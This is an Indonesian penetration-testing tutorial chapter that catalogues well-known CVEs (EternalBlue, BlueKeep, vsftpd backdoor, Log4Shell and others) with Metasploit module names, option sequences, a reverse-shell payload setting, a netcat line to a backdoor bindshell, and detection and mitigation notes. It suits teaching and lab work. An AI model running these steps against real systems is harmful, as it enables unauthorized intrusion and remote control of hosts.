# Black-Box Exploitation — Recon & Katalog Studi Kasus (§5)

> Bagian III, VI, VII buku. **Hanya untuk lab / sistem berizin.** Setiap kasus
> disertai catatan **deteksi & mitigasi** ringkas; rinciannya di
> `pertahanan-pelaporan.md`. Selalu `check` sebelum `run` bila modul mendukung.

## Reconnaissance dan Information Gathering

- **Pasif (OSINT)**: WHOIS, DNS, sertifikat TLS, Shodan/Censys, kebocoran publik.
  Tidak menyentuh target → aman dilakukan lebih dulu.
- **Aktif ringan** (di lab/izin):
  - Nmap: `db_nmap -sV -sC -p- <target>` (versi + skrip default).
  - Modul auxiliary scanner Metasploit:
    - `auxiliary/scanner/portscan/tcp`
    - `auxiliary/scanner/smb/smb_version`, `auxiliary/scanner/smb/smb_enumshares`
    - `auxiliary/scanner/ftp/ftp_version`, `auxiliary/scanner/ftp/anonymous`
    - `auxiliary/scanner/ssh/ssh_version`
    - `auxiliary/scanner/http/http_version`, `.../http_header`, `.../dir_scanner`
    - `auxiliary/scanner/mysql/mysql_version`, `auxiliary/scanner/snmp/snmp_enum`
  - Scanner non-destruktif plugin ini: `/msf-scan <target>`.
- **Analisis kerentanan**: cocokkan versi layanan → CVE → modul. Catat di DB
  (`vulns`, `notes`). Jangan percaya satu sumber; konfirmasi dengan `check`.

## Katalog studi kasus (per layanan / CVE)

Pola umum tiap kasus: **identifikasi → modul → opsi → eksekusi (lab) → deteksi/mitigasi.**

### FTP — vsftpd 2.3.4 backdoor (CVE-2011-2523)
- Modul: `exploit/unix/ftp/vsftpd_234_backdoor`
- Opsi: `set RHOSTS <ip>` → `run`. Backdoor membuka shell di port 6200.
- Deteksi/mitigasi: pakai paket resmi terverifikasi; IDS deteksi smiley `:)` pada
  login; pindai integritas biner.

### Samba — usermap_script (CVE-2007-2447)
- Modul: `exploit/multi/samba/usermap_script`
- Command injection via username. `set RHOSTS`, pilih payload reverse shell, `run`.
- Mitigasi: patch Samba; nonaktifkan `username map script`; batasi akses SMB.

### UnrealIRCd 3.2.8.1 backdoor (CVE-2010-2075)
- Modul: `exploit/unix/irc/unreal_ircd_3281_backdoor`
- Mitigasi: unduh dari sumber tepercaya; verifikasi checksum rilis.

### distcc (CVE-2004-2687)
- Modul: `exploit/unix/misc/distcc_exec`
- Eksekusi perintah via distccd terbuka. Mitigasi: jangan ekspos distccd;
  batasi ke host build tepercaya.

### Java RMI Server
- Modul: `exploit/multi/misc/java_rmi_server`
- Mitigasi: jangan ekspos RMI registry; aktifkan security manager; firewall 1099.

### Apache Tomcat Manager
- Enumerasi: `auxiliary/scanner/http/tomcat_mgr_login` (uji kredensial default
  **di lab**). Deploy WAR: `exploit/multi/http/tomcat_mgr_upload`.
- Mitigasi: hapus/ganti kredensial default manager; batasi akses ke /manager;
  jangan ekspos ke internet.

### PHP CGI Argument Injection (CVE-2012-1823)
- Modul: `exploit/multi/http/php_cgi_arg_injection`
- Mitigasi: patch PHP; hindari mode php-cgi; WAF.

### SMB — EternalBlue (MS17-010 / CVE-2017-0143/0144)
- Deteksi rentan: `auxiliary/scanner/smb/smb_ms17_010`.
- Eksploitasi: `exploit/windows/smb/ms17_010_eternalblue`
  `set RHOSTS` → `set PAYLOAD windows/x64/meterpreter/reverse_tcp` →
  `set LHOST` → `check` → `run`.
- Mitigasi: terapkan patch MS17-010; nonaktifkan SMBv1; segmentasi; blokir 445
  dari luar. Deteksi: lonjakan trafik SMB anomali, sinyal EternalBlue di IDS.

### RDP — BlueKeep (CVE-2019-0708)
- Deteksi: `auxiliary/scanner/rdp/cve_2019_0708_bluekeep`.
- Exploit: `exploit/windows/rdp/cve_2019_0708_bluekeep_rce` — **berisiko BSOD**;
  hanya di lab, pahami `set target` yang tepat.
- Mitigasi: patch; aktifkan NLA; batasi RDP (VPN/jump host); jangan ekspos 3389.

### Shellshock (CVE-2014-6271)
- Modul: `exploit/multi/http/apache_mod_cgi_bash_env_exec`
- Mitigasi: patch Bash; audit skrip CGI; WAF untuk pola `() { :; };`.

### Heartbleed (CVE-2014-0160)
- Modul: `auxiliary/scanner/ssl/openssl_heartbleed` (membocorkan memori — data
  sensitif). Mitigasi: patch OpenSSL; **rotasi kunci & sertifikat**; cabut sesi.

### Log4Shell (CVE-2021-44228)
- JNDI lookup pada Log4j → RCE. Uji di lab dengan aplikasi rentan yang disengaja.
- Mitigasi: upgrade Log4j; set `log4j2.formatMsgNoLookups=true` (versi lama);
  WAF untuk pola `${jndi:`; egress filtering LDAP/RMI.

### Dirty COW (CVE-2016-5195)
- Privilege escalation lokal Linux (race condition copy-on-write). Lihat
  `post/multi/recon/local_exploit_suggester`. Mitigasi: patch kernel.

### PrintNightmare (CVE-2021-34527)
- Print Spooler Windows → RCE/privesc. Mitigasi: patch; nonaktifkan Spooler bila
  tak perlu; batasi `Point and Print`.

### Spring4Shell (CVE-2022-22965)
- RCE pada Spring (data binding). Mitigasi: upgrade Spring/JDK; WAF.

## Katalog layanan tambahan (Bagian VI)

- **Telnet** — `auxiliary/scanner/telnet/telnet_version`, uji kredensial default
  **di lab** (`.../telnet_login`). Mitigasi: matikan Telnet, gunakan SSH.
- **r-services (rlogin/rsh/rexec)** — kepercayaan `.rhosts`. Mitigasi: nonaktifkan.
- **ingreslock (1524)** — sering bindshell backdoor; `nc <ip> 1524`. Mitigasi:
  investigasi kompromi, bangun ulang host.
- **MySQL** — `auxiliary/scanner/mysql/mysql_login`, `auxiliary/admin/mysql/mysql_sql`.
  Mitigasi: kredensial kuat, batasi bind-address, hapus akun anonim.
- **PostgreSQL** — `auxiliary/scanner/postgres/postgres_login`,
  `auxiliary/admin/postgres/postgres_sql`. Mitigasi: `pg_hba.conf` ketat.
- **VNC** — `auxiliary/scanner/vnc/vnc_none_auth`, `.../vnc_login`. Mitigasi:
  wajib auth + enkripsi (tunnel SSH/VPN).
- **NFS** — `showmount -e <ip>`; share world-readable. Mitigasi: batasi
  `/etc/exports`, `root_squash`.
- **SMTP** — `auxiliary/scanner/smtp/smtp_enum` (VRFY/EXPN). Mitigasi: matikan
  VRFY/EXPN; batasi relay.
- **X11** — `auxiliary/scanner/x11/open_x11`. Mitigasi: jangan `xhost +`.

## Kerentanan bersejarah (Bagian VII)

Heartbleed, Log4Shell, Dirty COW, PrintNightmare, Spring4Shell (dibahas di atas) —
pelajari sebagai studi dampak luas & pentingnya *patch management* dan
*defense in depth*.
